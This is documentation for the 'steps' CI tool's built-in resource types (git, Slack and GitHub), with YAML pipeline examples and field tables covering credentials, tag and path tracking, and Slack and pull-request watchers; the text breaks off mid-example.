# Resources

A **resource** is something outside the pipeline that has versions: a git branch, a queue of pull requests, a build artifact, a counter in a file. A **resource type** is the code that knows how to talk to one.

Every example on this page (and every other page) is a complete pipeline, verified by the test suite. Blocks that need the network or real credentials say so; everything else runs as shown.

```yaml noexec=network
resources:
  - name: repo        # the artifact directory a get creates, and the name steps use
    type: git         # which resource type
    source:           # configuration for that type — type-specific; a built-in refuses keys it does not read
      uri: https://github.com/jtarchie/ci.git
      branch: main

jobs:
  - name: build
    plan:
      - get: repo     # fetch it — the contents land in ./repo
      - task: compile
        inputs: [repo]
        run: cd repo && go build ./...
```

`git` ships with steps, so that pipeline needs no `resource_types:` block; neither do [the GitHub types](#the-built-in-github-types), [the Linear types](#the-built-in-linear-types), Slack's, `cron`, [`registry-image`](#the-built-in-registry-image-type), [`s3`](#the-built-in-s3-type) and [`webhook`](webhooks.md). For anything else, you write the type yourself.

**A built-in type's `source:` and `params:` are closed.** steps owns every built-in's code, so it knows each key the type reads, and `steps validate` refuses the rest: a misspelled `chanels:` or a Concourse habit like `params: {depth: 1}` on a get is a load error naming the key and the ones the type does read, not a setting nobody applies. No built-in's get takes `params:`; what it fetches is set on `source:`. Values are typed as well, so `limit: "200"` is refused where `limit: 200` loads. A type you write keeps Concourse's rule, where `source:` and `params:` are the type's own business and steps passes them through unread — and so does a pipeline that declares its own type under a built-in's name, which replaces the built-in: that is the pipeline's choice to make. `webhook` is the one name that cannot be taken, since deliveries are routed to a resource by it.

## The built-in `git` type

| `source:` field | required | meaning |
|---|---|---|
| `uri` | yes | anything `git` can clone — https, ssh, or a local path |
| `branch` | no | omitted follows the remote's `HEAD` |
| `fetch` | no | `true` refreshes a local-path `uri` before each check; default `false` |
| `tag_pattern` | no | a glob such as `v*`: track tags instead of a branch; see [Tags](#tags) |
| `token_env` | no | the variable holding an https token; see [Credentials](#credentials) |
| `private_key_env` | no | the variable holding an ssh private key; see [Credentials](#credentials) |
| `paths` | no | git pathspecs: only a commit that changes one of them is a new version; see [Paths](#paths) |
| `ignore_paths` | no | git pathspecs taken back out: a commit that changes only these is no new version |

A local-path `uri` costs no network clone — the right call for a large repository — but the check reads that clone's refs as they are, so the version is whatever the clone last fetched, however long ago that was. `fetch: true` fixes that: each check first fetches `branch` from the clone's remote (`branch.<name>.remote`, else `origin`) into `refs/remotes/<remote>/<branch>` and reports that ref, so the version is the remote's head. It moves exactly that one ref — never the working tree, a local branch, tags or `FETCH_HEAD` — so a developer's own `main` sitting behind changes nothing. It needs an absolute path and a `branch:` (both checked at load; a remote `uri` is refused, being fresh already), git 2.32 or newer (what `GIT_CONFIG_GLOBAL` needs; every command of this type sets it), a clone owned by the user running steps, and a remote the resource can reach with what its `source:` names (see [Credentials](#credentials)): an ssh remote with neither `token_env` nor `private_key_env` fails the check by name, and a poll has no terminal, so a prompt fails the fetch instead of waiting. A failed fetch fails the check, so `steps web` reports no version rather than a stale one; like any failing check, it holds back only this resource until a later check succeeds, and the pipeline's other resources keep triggering. Turning `fetch:` on changes which commit is reported, and `source:` is part of the cache key, so expect one fresh build. The built-in type refuses any other `source:` key, so a misspelled `fecth:` is a load error rather than a flag nobody reads.

```yaml noexec=network
resources:
  - name: repo
    type: git
    source:
      uri: /srv/clones/steps # an absolute path to a local clone
      branch: main
      fetch: true            # report the remote's main, not whatever the clone last fetched

jobs:
  - name: build
    plan:
      - get: repo
        trigger: true
      - task: compile
        inputs: [repo]
        run: cd repo && go build ./...
```

It fetches the exact commit the plan pinned, shallowly, so a branch that moves mid-run still gives you the version that was planned.

### Running it in an image

The type runs the `git` binary on the machine steps runs on. To run it in a container instead, as Concourse runs every resource type, name it in `resource_types:` with only `image:`: the entry is the built-in, with all of its rules, run in that image. The image needs `git` and `sh`. Here steps picks no default, so nothing is downloaded that the pipeline does not name; a worker is the exception, below. An entry that sets `config:` is a type of its own and replaces the built-in.

```yaml noexec=network
resource_types:
  - name: git
    image: alpine/git          # the built-in's check, in and out run here

resources:
  - name: repo
    type: git
    source:
      uri: https://github.com/jtarchie/steps.git
      branch: main

jobs:
  - name: build
    plan:
      - get: repo
      - task: compile
        image: golang:1.26
        inputs: [repo]
        run: cd repo && go build ./...
```

`env:`, `user:`, `network:` and the rest of a type's [container settings](infra.md#container-execution-image) apply as they would to any type. The `github-prs` and `github-comments` types take the same entry for [`checkout: git`](#checkout-git-a-repository-to-run-git-in). The other built-ins run no command, so an entry giving one of them an image is a load error.

A `uri:` that is a path on this machine (an absolute or relative path, or `file://`, which `fetch: true` always is) is refused under an image: the container cannot see the path. Give a remote uri, or drop the image.

Placed by [`tags:`](infra.md#remote-workers-tags) (the resource's, an inherited one, or `steps web --default-tag`) on a worker that runs containers (`local:`, `docker+ssh://`, `aws://`, `gcp://`, `do://`, `fly://`), a git resource with no image runs in `buildpack-deps:bookworm-scm`, Docker's official image with `git` and `ssh`, rather than being refused; the check, get and put all run there. An entry with `image:` still wins. On `ssh://` it runs the worker's own `git`, as here. The default image is not part of the resource's [version history](#version-history), so moving a resource onto a worker keeps it. A `uri:` that is a path on this machine is the same problem there: the worker cannot see it.

### Paths

`paths:` narrows a branch to the commits that change something under them, as Concourse's git resource does: the version is the newest such commit, so a commit elsewhere in the repository is no new version and triggers nothing. `ignore_paths:` takes paths back out, and works alone too (every commit but those that touch only, say, `docs/`).

```yaml noexec=network
resources:
  - name: tools-image-src
    type: git
    source:
      uri: https://github.com/jtarchie/steps.git
      branch: main
      paths: [Dockerfile, go.mod]            # only a commit that changes one of these is a new version
      ignore_paths: ["*.md"]                 # and not one that changes only markdown

jobs:
  - name: build
    plan:
      - get: tools-image-src
      - task: show
        inputs: [tools-image-src]
        run: git -C tools-image-src log -1 --format=%s -- Dockerfile go.mod | grep -c .
        assert:
          stdout: "1"
    assert:
      execution: [tools-image-src, show]
      outcome: succeeded
```

- **Entries are git pathspecs**: a directory (`images/tools`) covers what is under it, and `*`, `?` and `[...]` match as git's do, across `/`.
- **The checked-out commit is the one that touched them**, not the branch's head: a get gives you the tree as of that commit, which for a build triggered by those paths is the tree that changed.
- **No commit touching them yet is no versions**, not an error.
- **How it is read.** A remote `uri` is cloned for each check, bare and without file contents (a pathspec reads trees, not blobs); with `fetch: true` the local clone's fetched branch is read in place, with no clone at all. `ls-remote`, the plain check, cannot say which files a commit changed.
- **Not with `tag_pattern`**: a tag is a version whatever its commit touched, so the load refuses the pair.

### Tags

`tag_pattern` makes the resource follow tags, not a branch. A check lists the remote's tags matching the glob and returns one version per tag, oldest first by version order (`v2` before `v10`, where plain sorting would put `v10` first), each `{tag, ref}` with `ref` the commit the tag points at: an annotated tag is peeled to its commit, so `ref` is the same sha a branch version carries. A repository with no matching tag has no versions yet, which is not an error. A get checks out that commit with full history and every tag, because release tooling reads both (a changelog finds the previous tag with `git describe --tags --abbrev=0 <tag>^`); it is the one place this type is not shallow. `git describe --tags --exact-match` names the checked-out tag, and fails with `tag <name> moved since it was checked` if the tag now points elsewhere: a moved tag would otherwise build a commit nobody planned. The version carries `ref`, so a tag that is moved to a new commit is a new version.

Tags are read-only here. `tag_pattern` is refused at load together with `branch`, with `fetch: true` (which refreshes a clone's branch; tags are listed from the `uri` itself, local path or remote) and on a resource a job puts to. `token_env` and `private_key_env` apply to the check and the get exactly as they do for a branch. Concourse's `tag_filter` and `tag_regex` instead walk a branch's history for tagged commits; this is steps' own.

```yaml noexec=network
resources:
  - name: release-tag
    type: git
    source:
      uri: https://github.com/jtarchie/steps.git
      tag_pattern: "v*"      # v1.2.0, v1.10.0, ...: one version per tag, oldest first

jobs:
  - name: build
    plan:
      - get: release-tag
        trigger: true
      - task: show
        inputs: [release-tag]
        run: git -C release-tag describe --tags --exact-match
```

### Credentials

A git resource authenticates with what its `source:` names and **nothing else**, as Concourse's git resource does by running in a container. Nothing of yours is read: not `~/.gitconfig`, its credential helpers or `url.<base>.insteadOf` rewrites, not `~/.ssh/config`, your ssh agent or your default keys. A poll runs unattended, and one that reached an agent which asks a person would ask every interval.

- With neither `token_env` nor `private_key_env`, a public https `uri` and a local path work, and nothing else does. An ssh `uri` is a load error, and `fetch: true` on a clone whose remote is ssh fails the check naming `token_env`.
- A local `uri`'s own `.git/config` is still read: that clone is what `source:` names.
- `token_env` answers git's https credential request with `x-access-token` and the variable's value, for the `uri`'s host only. It needs an https `uri`. With `fetch: true` the clone's remote is fetched at its https form even when it is spelled `git@host:path` or `ssh://`, into the same `refs/remotes/<remote>/<branch>`, so a developer's ssh origin never reaches the ssh agent.
- `private_key_env` writes the key to a file only the step's user can read, removed when the command ends, and runs ssh with no config file, no agent and that key alone. It needs an ssh `uri`. Host keys are not checked, as Concourse's git resource does not check them.
- The variable must be one the resource's commands can see: listed in its `env:`, or a key of its [`secrets:`](secrets.md), which keeps the value out of the daemon's own environment and masks it in output. Either way it is read inside the shell, never written into the rendered command. Unset or empty fails the command by name.

Setting both is a load error: a resource authenticates one way.

### Pushing: `put`

A put pushes `HEAD` of a directory in its inputs to `uri`, or the commit `ref` names. The names are Concourse's git resource's, plus `force_with_lease` and `ref`:

| `params:` field | required | meaning |
|---|---|---|
| `repository` | yes | the repository to push, a path inside the put's `inputs:` |
| `branch` | unless `source.branch` | the branch to push to; overrides `source.branch` |
| `force` | no | push even if the branch is not an ancestor of `HEAD` |
| `force_with_lease` | no | a commit sha the remote branch must still be on, or the push fails; a forced push that cannot overwrite someone else's |
| `ref` | no | a commit sha, or any revision `git rev-parse --verify <ref>^{commit}` accepts, inside `repository`, pushed instead of `HEAD`; one that is no commit fails the put naming `params.ref` before anything is sent. Combines with `force` and `force_with_lease`, so a put can push exactly the sha an earlier step checked, under a lease |

It never runs the tree's hooks (`--no-verify`): an earlier step may have run the repository's own setup, and a pre-push hook would run holding the credential. Nor does it read the tree's `.git/config`, whose `url.<base>.insteadOf` or proxy could send the credential to another host. The put's version is `{ref}`, the sha it pushed (the one `params.ref` resolved to, when set), and lands in this resource's history like any put's — so as in Concourse, a pipeline that triggers on one branch and pushes another uses two resources, one to read and one to write.

```yaml noexec=credentials
resources:
  - name: app
    type: git
    env: [GH_TOKEN]
    source:
      uri: https://github.com/acme/app.git
      branch: main
      token_env: GH_TOKEN        # this token only

  - name: release
    type: git
    env: [GH_TOKEN]
    source:
      uri: https://github.com/acme/app.git
      branch: release
      token_env: GH_TOKEN

  - name: mirror
    type: git
    env: [MIRROR_KEY]
    source:
      uri: git@git.example.com:acme/app.git
      private_key_env: MIRROR_KEY  # this key only: no ~/.ssh/config, no agent

jobs:
  - name: promote
    plan:
      - get: app
        trigger: true
      - get: release
      - task: lease
        inputs: [release]
        outputs: [meta]
        run: git -C release rev-parse HEAD > meta/lease
      - load_var: lease
        inputs: [meta]
        file: meta/lease
      # Move release to main's head, unless someone pushed to release since the get above.
      - put: release
        inputs: [app]
        params:
          repository: app
          force_with_lease: ((.:lease))
      - put: mirror
        inputs: [app]
        params:
          repository: app
          branch: main
          ref: HEAD~1   # the commit before HEAD; a sha an earlier step checked works the same
          force: true
```

## The built-in `slack-mentions`, `slack-reply` and `slack-reaction` types

Three more built-ins, [expression-backed](expr.md) but for `slack-reaction`'s check, which steps runs itself — Slack is a JSON HTTP API and nothing else, so there is no container and no `curl`/`jq` dependency to carry. `slack-mentions` is get-only: every unanswered `@mention` of the bot in a channel, plus every message in a 1:1 DM (no `@mention` required there — nobody types one in a 1:1 chat), oldest first, as a `{channel, ts, thread_ts, user}` version — `ts` is the message that named the bot, `thread_ts` the thread it lives in (the same value, for a top-level message), `user` who wrote it. `slack-reply` is put-only: posts a message, threaded or top-level. `slack-reaction` puts an emoji on a message, takes one off, or swaps one for another in a single publish — and, as a get, watches for messages the token's user reacted to with a given emoji ([below](#watching-for-a-reaction-a-slack-reaction-get)).

Cold start does not mean a backlog: like every resource, the first-ever check of a freshly-deployed `slack-mentions` records everything it finds and answers only the newest of it — see [Version history](#version-history) below. That rule is a `steps web` behavior; `steps run` has no persisted cursor, so every `steps run` check is a first check.

A cursorless check is also **bounded in what it asks Slack**. Finding a mention written as a reply means one `conversations.replies` call per thread, and the cursor is what normally keeps that set small — no cursor means every thread that has ever been replied to qualifies. On a workspace with more threads than the rate limit allows calls for, that check gets throttled, and a throttled check reports no version, which leaves no cursor for the next one: a watcher that can never run once. So a check with no cursor looks at the five most recently active threads and stops.

Under `steps web` that costs nothing that is ever built: everything below the newest version a first check reports is marked already-taken, and the cursor it leaves behind lifts the bound for every poll after it. Under `steps run` the bound never lifts, because no cursor is ever persisted — a mention written inside the sixth-most-recently-active thread is not delivered. Use `steps web` for a Slack bot; `steps run` is for a one-shot answer to whatever is most recent.

```yaml noexec=network
resources:
  - name: mentions
    type: slack-mentions
    source:
      channels: [] # optional; [] (the default) is every channel the bot is in
      limit: 200    # optional; per-channel messages fetched per check, default 200
      token_env: SLACK_BOT_TOKEN  # optional; the default
      base_url: https://slack.com # optional; the default — a test points it at a fake

  - name: reply
    type: slack-reply
    source:
      base_url: https://slack.com # optional; the default

  - name: reaction
    type: slack-reaction
    source: {}

  # A second bot, in the same pipeline, answering as someone else: env: adds
  # SECOND_BOT_TOKEN to just THIS resource's own allow-list (the type's own
  # env: still only names SLACK_BOT_TOKEN), and source.token_env picks it.
  - name: reply-as-support-bot
    type: slack-reply
    env: [SECOND_BOT_TOKEN]
    source:
      token_env: SECOND_BOT_TOKEN

jobs:
  - name: answer-mention
    plan:
      - get: mentions
        trigger: true
        version: every    # answer every mention found, not just the newest
      - put: acknowledge       # 👀 — somebody is on it
        resource: reaction
        inputs: [mentions]     # the reaction type picks the mention's ts
        params: {add: eyes}
      - task: compose
        outputs: [answer]
        run: echo "got it, working on it" > answer/reply.md
        on_failure:            # ❌, and the 👀 goes away
          put: failed
          resource: reaction
          inputs: [mentions]
          params: {add: x, remove: eyes}
      - put: reply
        inputs: [mentions, answer] # the reply type picks the mention's thread_ts
        params: {from: mentions}   # optional with one fetched input; names it when there are several
      - put: answered          # ✅, and the 👀 goes away in the same publish
        resource: reaction
        inputs: [mentions]
        params: {add: white_check_mark, remove: eyes}
```

All three need `SLACK_BOT_TOKEN` (a bot token, `xoxb-`) in the environment, for an app with `chat:write`, `reactions:write`, `channels:history`, `channels:read`, `im:history` and `im:read` (plus `groups:history`/`groups:read` for private channels), installed to the workspace and **invited** to every channel it should watch or post to. Membership is what grants both reading history and appearing in `users.conversations`, so `/invite` *is* the subscribe action — `app_mentions:read` is not needed, since this polls rather than using the Events API.

1:1 DMs are always watched too, with no `@mention` required — there is no `source:` field to turn this off. Group DMs (`mpim`) are not watched at all; a group is closer to a channel (several humans, bot is one more party) than a 1:1, so it keeps the explicit-mention rule instead.

| `source:` field (any of the three) | required | meaning |
|---|---|---|
| `channels` (`slack-mentions`) | no | `[]` watches every channel (and 1:1 DM) the bot is in; a list of ids narrows it |
| `limit` (`slack-mentions`) | no | per-channel messages fetched per check, default `200` |
| `emoji` (`slack-reaction`) | to get | the emoji to watch for, no colons |
| `done` (`slack-reaction`) | no | an emoji that, left by the token's user, means "answered": the message is no longer reported |
| `limit` (`slack-reaction`) | no | `reactions.list` page size, default `100` |
| `pages` (`slack-reaction`) | no | how many pages a check reads, default `5` |
| `channel` (`slack-reply`) | no | where a put with no fetched input and no `thread/channel` file posts, as a top-level message: a channel id, or a user id for a DM |
| `base_url` (any) | no | overrides `https://slack.com` — for pointing a test at a fake server; plain `http` is accepted only for a loopback host (`localhost`, `127.0.0.0/8`, `::1`), as for `github-prs`'s `endpoint`, because the token would otherwise travel in cleartext |
| `token_env` (any) | no | overrides `SLACK_BOT_TOKEN` as the env var name to read the token from; it must be a variable NAME, and a value that is not one (a pasted token) is a load error |

`token_env` alone isn't enough to widen what a resource can read — `env()` only sees names its resource TYPE already declares (all three declare `SLACK_BOT_TOKEN`, shared by every resource of that type), which is what keeps a shared, possibly-external expr type from reading whatever variable a `source:` names. A resource naming a different token also needs `env:` *on the resource itself* to add that name to its own allow-list — `env:` and `source:` together, as in `reply-as-support-bot` above. Naming `token_env` without the matching `env:` entry is a run-time error (`env(...): not in this resource type's env:`), not a silent fall-back to `SLACK_BOT_TOKEN`. (`env:` on a resource only means something for an expr- or shell-backed type — an mcp-backed type authenticates via its `mcp_servers:` entry and rejects `env:` at load time.)

**A mention inside a thread arrives with its thread.** `mentions/thread.json` is the whole conversation the mention was written in (Slack's `conversations.replies` payload: parent first, then replies), fetched by `thread_ts` — asking Slack for a *reply's* `ts` answers with that one message and nothing around it, which is an agent being handed a question with no context. `slack-reply` posts the answer back with `thread_ts` too: a reply's `ts` is not a thread id.

**`mentions/user` is who asked**: the Slack user id of the person whose message is the mention, never the author of the thread it was written in. It is the file an agent step's [`memory: { scope_from: mentions/user }`](agents.md#memory-across-runs-memory) names, so a bot's memory is filed per person. The id rides in the version (as `thread_ts` does) because `thread.json` can be cut off at exactly the end where the mention is. A version recorded before it carried one looks the author up in the thread instead, and writes an empty file if that fails, which a `memory:` step refuses rather than guessing.

**A reaction goes on the message; a reply goes to the thread — and the types choose.** Both read the mention off the put's `slack-mentions` input with [`version()`](expr.md#versionname--version): `slack-reply` posts to its `thread_ts`, `slack-reaction` marks its `ts`, because they want different values out of the same version — `thread_ts` is the conversation to answer in, while `ts` is the one message a person actually wrote. Hand a reaction the thread's id and the emoji lands on the parent of the thread instead — indistinguishable from correct when the mention was top-level, wrong every time somebody asked inside an existing conversation. That choice is made once, in each type, rather than in every pipeline. With more than one fetched input (`inputs: all`, or a second get), `params: {from: mentions}` names the one to answer; without it the put fails naming them.

A `slack-reaction` put takes `params.add` (an emoji name, no colons), `params.remove`, or both for a swap in one publish. At least one is required: a put with neither is refused at load, as a [`github-reaction`](#the-built-in-github-types) one is.

**Marking a message twice is not an error.** `already_reacted` (the emoji this put wanted is already there) and `no_reaction` (the one it wanted gone is already gone) are the API saying the world is in the state being asked for, so the put succeeds. They arrive on any replay, resume, or re-run, and failing there would turn re-running a build into a red one over an emoji. Every other refusal fails the put — most usefully `missing_scope`, since `reactions:write` is not implied by `chat:write` and a bot that quietly stops marking anything is a failure nobody notices.

**A mention inside a thread counts**, and `limit:` is what decides whether it can be found. Slack's `conversations.history` returns top-level messages only, and a reply does not change its parent's `ts` — so the window the check reads channel history over is `limit` messages, deliberately *wider* than the cursor, and the cursor decides only what inside that window is new. A thread whose parent carries a `latest_reply` newer than the cursor is read; every other thread costs nothing.

**Three known gaps** remain, all bounded by a limit and all needing Slack pagination to close:

- A thread whose parent has scrolled past `limit` messages of its channel's history is invisible, however active the thread still is. How long that takes is how chatty the channel is; raising `limit:` buys more room, but only as much as Slack allows: since 2025-05-29 a bot **distributed** outside the Marketplace is capped at 15 messages per request and one request a minute, whatever `limit:` says. An internal app built for a single workspace — the usual case for a self-hosted pipeline — is excluded from that cap and honors `limit:` as written.
- `mentions/thread.json` is truncated at its *newest* end for a thread longer than 1000 messages — Slack returns a thread oldest-first — so the mention itself can be missing from a very long thread.
- More than `limit` new top-level messages in one channel between two checks lose the overflow *permanently*, not just delayed — the cursor advances to the newest `ts` seen anywhere, so whatever `limit` cut off now sits below the new cursor and is never asked for again.

Where each put type aims comes from a fetched `slack-mentions` input (or the one `params.from` names). With no fetched input — a top-level post to a fixed channel, or a message that did not come from a mention — it reads files an upstream step wrote instead. The text is a file: `file()` takes what `inputs:` put on disk directly, so a reply containing backticks or `$(…)` is data, never something a shell might run. Job-level hooks take no `inputs:` and run outside any one build, so a ❌ belongs on a step's `on_failure:`, as above, and a hook posts with [`source.channel` and `params.text`](#a-job-level-hook-posts-with-sourcechannel-and-paramstext) instead.

| file | read by | required | meaning |
|---|---|---|---|
| `answer/reply.md` | `slack-reply` | unless `params.text` | the message text |
| `thread/channel` | `slack-reply` | without a fetched input or `source.channel` | the channel id to post to |
| `thread/ts` | `slack-reply` | no | a parent message's `ts` — posts as a reply in that thread; omit to post a new top-level message |
| `target/channel` | `slack-reaction` | without a fetched input | the channel id of the message to mark |
| `target/ts` | `slack-reaction` | without a fetched input | the `ts` of the message to mark |

**Where a `slack-reply` posts, in order:** the fetched input's version (a thread reply), else the `thread/` files, else `source.channel` (a top-level message). A put with none of the three fails naming all of them.

### A job-level hook posts with `source.channel` and `params.text`

A job's `on_failure`/`on_error` hook runs in an empty workspace: no `inputs:`, so no mention and no files. `source.channel` is where it posts instead, and `params.text` is the message, so a hook can DM you when a build breaks. Slack takes a user id (the `U…` in a profile's "Copy member ID") as a channel and opens the DM with the bot, so `source.channel` is either one. `params.text` is data like the file, sent as JSON and never through a shell, and it is refused when empty or when the put also carries `answer/reply.md`. A hook's own fields take no `((var))`, but a resource's `source:` does, so `channel:` is where a per-machine user id goes. This job fails on purpose and its `assert:` clears that, to show the hook ran.

```yaml slack=hook-dm
resources:
  - name: operator-dm
    type: slack-reply
    source:
      channel: U024BE7LH # a user id DMs; a channel id (C…) posts to the channel

jobs:
  - name: build
    plan:
      - task: compile
        run: "false"
    assert:
      execution: [compile, notify]
      outcome: failed
    on_failure:
      put: notify
      resource: operator-dm
      params: {text: "the build job failed; `steps runs -p build` knows more"}
```

There is deliberately no `check:`/`in:` on `slack-reply` and no `out:` on `slack-mentions` — `get: reply` or `put: mentions` are both load errors, as a `put` is against any type without an `out:`.

### Watching for a reaction: a `slack-reaction` get

React to any message with an emoji and a build answers it. `source.emoji` makes a `slack-reaction` resource a watcher; its check reports every message the **token's user** reacted to with that emoji, oldest first, as the same `{channel, ts, thread_ts, user}` version `slack-mentions` reports — so `slack-reply` answers in the thread and a `slack-reaction` put marks the message, reading it unchanged. `noexec` because it reaches a real workspace.

```yaml noexec=network
resources:
  - name: tagged
    type: slack-reaction
    env: [SLACK_USER_TOKEN]
    source:
      token_env: SLACK_USER_TOKEN # a user token: whose reactions count
      emoji: robot_face           # the ask
      done: white_check_mark      # your own ✅ = answered, never reported again
      limit: 100                  # optional; reactions.list page size, default 100
      pages: 5                    # optional; pages a check reads, default 5
      base_url: https://slack.com # optional; the default

  - name: reply
    type: slack-reply
    env: [SLACK_USER_TOKEN]
    source: {token_env: SLACK_USER_TOKEN}

  - name: mark                    # a second resource: a watcher cannot be put to
    type: slack-reaction
    env: [SLACK_USER_TOKEN]
    source: {token_env: SLACK_USER_TOKEN}

jobs:
  - name: answer
    plan:
      - get: tagged
        trigger: true
        version: every
      - task: compose
        inputs: [tagged]
        outputs: [answer]
        run: echo "on it" > answer/reply.md
      - put: reply
        inputs: [tagged, answer]
      - put: mark
        inputs: [tagged]
        params: {add: white_check_mark, from: tagged}
```

**The token decides whose reactions count.** Slack's `reactions.list` lists the reactions the token's own user made, and nothing else. A user token (`xoxp-`, with `reactions:read`) makes the watch "messages I reacted to"; the default bot token watches only reactions the bot itself left. Watching anybody's reaction is the Events API's `reaction_added`, a [webhook](webhooks.md), not a poll.

**`done` is the durable "answered".** Your own done emoji on a message drops it from the check, and it lives in Slack rather than the state database, so resetting the database cannot answer a thread twice — and adding it by hand suppresses a message. Each item carries the message's whole reaction list, so both filters require the token's user among that emoji's users: a message where you left 👍 and someone else left the watched emoji does not match.

**A watcher cannot be put to.** A put records its own version on the resource it publishes to, and the watching get would fetch that as new and answer the message again — so a put to a resource with `source.emoji` is refused at load, as is a get from a `slack-reaction` resource without one. Mark through a second resource, as `mark` above does.

**There is no cursor.** `reactions.list` reports no reaction time, so a cursor over message `ts` would make reacting to an old message do nothing. Each check reads up to `pages` pages of `limit` items and lets version identity dedupe. Slack does not document the list's order: if it is by message age, a freshly reacted old message sits deep and only `pages` decides whether it is found.

**Watchers on one token share a list.** Slack allows roughly 20 `reactions.list` calls a minute per token, and every check costs up to `pages` of them. So `steps web` reads the list once per token for half a poll interval and hands it to every watcher, in any pipeline, whose token, `base_url`, `limit` and `pages` match; each filters it for its own emoji. A second emoji to watch for costs no more calls. A build's own check always asks for itself.

Besides `version.json`, `thread.json` and `user` (who wrote the reacted message), the get writes **`message.json`**: the reacted message itself, so nothing downstream has to find it in the thread by `ts`. A thread longer than 1000 messages is cut at its newest end, where a fresh reaction usually is, so a message missing from `thread.json` is fetched on its own.

## The built-in GitHub types

Thirteen built-ins, split by what they do, the way the Slack ones are. `github-prs`, `github-comments`, `github-issues` and `github-releases` **find work**: they have a check and an in, and no out. `github-pr-comment`, `github-pr-review`, `github-reaction`, `github-label`, `github-assignee`, `github-issue`, `github-pr`, `github-pr-merge` and `github-status` **publish**: they have an out and nothing else. The split is not tidiness. A put records its version in its own resource's history, so one type that both watched pull requests and commented on them would put every comment it posted into the history it triggers from.

steps talks to GitHub itself. Nothing needs `gh`, `git` or `curl`, on this machine or any other, and the tree a get fetches is an ordinary artifact here: a task under [`image:`](infra.md#container-execution-image) or [`tags:`](infra.md#remote-workers-tags) reads it the way it reads any other. That also means none of the eleven can be placed with `tags:` themselves, as for every type that runs inside this process. The one exception is the clone of a [`checkout: git` in an image](#on-a-worker), which is a command and goes where the get is placed.

All eleven read a token from `GH_TOKEN`, the variable `gh` reads first, so `export GH_TOKEN=$(gh auth token)` is the whole setup on a machine where `gh` is logged in. `source.token_env` names a different variable, for a second identity. The token is required, not optional: GitHub gives an unauthenticated caller sixty requests an hour, which a poller spends in minutes. `steps validate` refuses a pipeline whose token variable is unset, before anything runs.

Each reports [facts](#facts-what-a-get-or-put-says-about-its-version) from the answers GitHub already sends, at no extra request: a `github-prs` get the pull request's `url`, `title` and `author`; a `github-comments` get the comment's `url` and `author`; a `github-issues` get the issue's `url`, `title` and `author`; a `github-releases` get the release's `url`, `tag`, `name` and `commit_sha`; a `github-pr-comment` or `github-pr-review` put the new comment's or review's `url`; a `github-issue` put the new issue's `url` and `title`; a `github-pr` put the pull request's `url` and `title`; a `github-pr-merge` put the pull request's `url` and the `merge_sha` it made; a `github-status` put the status's `state` and `context`. `github-reaction`, `github-label` and `github-assignee` create nothing with a page of its own and report none.

### `github-prs`: open pull requests

```yaml github=review
resources:
  - name: pr
    type: github-prs
    source:
      repo: acme/app
      review_requested: "@me"    # quoted: @ cannot start a plain YAML value
      base: main
      labels: [ready-for-review]
      draft: false

  - name: summary
    type: github-pr-comment
    source:
      repo: acme/app

jobs:
  - name: review
    plan:
      - get: pr
        trigger: true
        version: every           # one build per pull request, and per push to it
      - task: read
        inputs: [pr]
        outputs: [notes]
        run: |
          echo "#$(cat pr/pr.number) changes $(grep -c '^diff --git' pr/pr.diff) file(s) since $(cut -c1-7 pr/pr.mergebase)" | tee notes/body.md
          test -x pr/bin/test.sh
        assert:
          stdout: "#42 changes 2 file(s) since 1a2b3c4"
      - put: summary
        inputs: [pr, notes]
        params:
          body_file: notes/body.md
          from: pr               # optional here: pr is the only input naming a pull request
    assert:
      execution: [pr, read, summary]
      outcome: succeeded
```

A version is `{number, sha, base}`: the pull request, its head commit and the merge base of that commit with the branch it is into, so a push is a new build and a wording change to the title is not. `base` is there because the change *is* the diff from it to the head: when the branch underneath moves while the head stays put, a stacked pull request whose parent branch was pushed or one retargeted, the diff GitHub shows changes, and so does the version. The base branch's tip would not do, since every merge into it would rebuild every open pull request; the merge base moves only when the change does. That costs a compare per pull request, beside the one search, but under `steps web` only when its head or its base branch's tip moved since the daemon last asked, by a poll or by a build's own check, since the merge base depends on nothing else; `steps run` compares every one. A compare GitHub refuses fails the check rather than leaving the pull request out. A version minted before `base` existed has none and is fetched against the base branch as it is at the get. The check reports them by number, oldest first. Every filter narrows, and a pull request is a version only while it is open and matches all of them:

| `source:` field | required | meaning |
|---|---|---|
| `repo` | yes | `owner/name` |
| `author` | no | who opened it |
| `assignee` | no | someone it is assigned to |
| `review_requested` | no | someone whose review it directly requests; GitHub clears the request once they submit one, so the trigger empties itself |
| `labels` | no | labels that must all be on it |
| `base` | no | the branch it would merge into |
| `draft` | no | `true` keeps only drafts, `false` only ready ones; both when unset |
| `checkout` | no | `false` skips the tree and writes only the metadata files; `git` lays down a git repository instead of the tree ([below](#checkout-git-a-repository-to-run-git-in)); default `true` |
| `include` | no | `[reviews]` also writes the pull request's reviews ([below](#include-reviews-what-reviewers-have-said)); default none |
| `token_env` | no | the variable holding the token; default `GH_TOKEN` |
| `endpoint` | no | the REST API base; default `https://api.github.com`, and `https://<host>/api/v3` for GitHub Enterprise Server; plain `http` is accepted only for a loopback host (`localhost`, `127.0.0.0/8`, `::1`), because the token would otherwise travel in cleartext |

`@me` in any of the three login fields is the token's own user. A get writes the tree at the version's commit, then these beside it:

| file | what it holds |
|---|---|
| `pr.json` | the pull request, as GitHub's API describes it |
| `pr.diff` | the change as of the version's commit, from the version's merge base |
| `pr.number`, `pr.sha` | the version |
| `pr.mergebase` | the version's merge base, the commit it branched from, for a step that wants to stage the change onto it |
| `pr.url` | its page |
| `pr.reviews.json` | with `include: [reviews]`: the submitted reviews, oldest first |
| `pr.pending_review.json` | with `include: [reviews]`: the token user's own unsubmitted draft, and only when there is one |

The diff is computed from the version's merge base to its commit rather than read from the pull request, whose own diff is always of its *current* head and base, so a pinned or replayed version, or a build that waited while the base branch moved, sees the change as it was when the check found it. A review whose comments sit on lines of that diff is one GitHub can place: one taken against a later base can name a file the pull request no longer changes, and GitHub refuses the whole review over it. A repository that has a file of one of those names at its root is refused by name rather than overwritten; set `checkout: false` and fetch the tree with a `git` resource there.

#### `include: [reviews]`: what reviewers have said

A pipeline that reviews a pull request more than once wants to know what it already said: how many reviews it has sent, and whether a draft of its own is already waiting. That lives on GitHub, beside the pull request, where a wiped state database cannot reset it. `include: [reviews]` writes it:

```yaml github=pr-reviews
resources:
  - name: pr
    type: github-prs
    source:
      repo: acme/app
      review_requested: "@me"
      checkout: false
      include: [reviews]

jobs:
  - name: review
    plan:
      - get: pr
        trigger: true
      - task: read
        inputs: [pr]
        run: |
          sent=$(grep -o '"state":"[A-Z]*"' pr/pr.reviews.json | tr '\n' ' ')
          draft=none
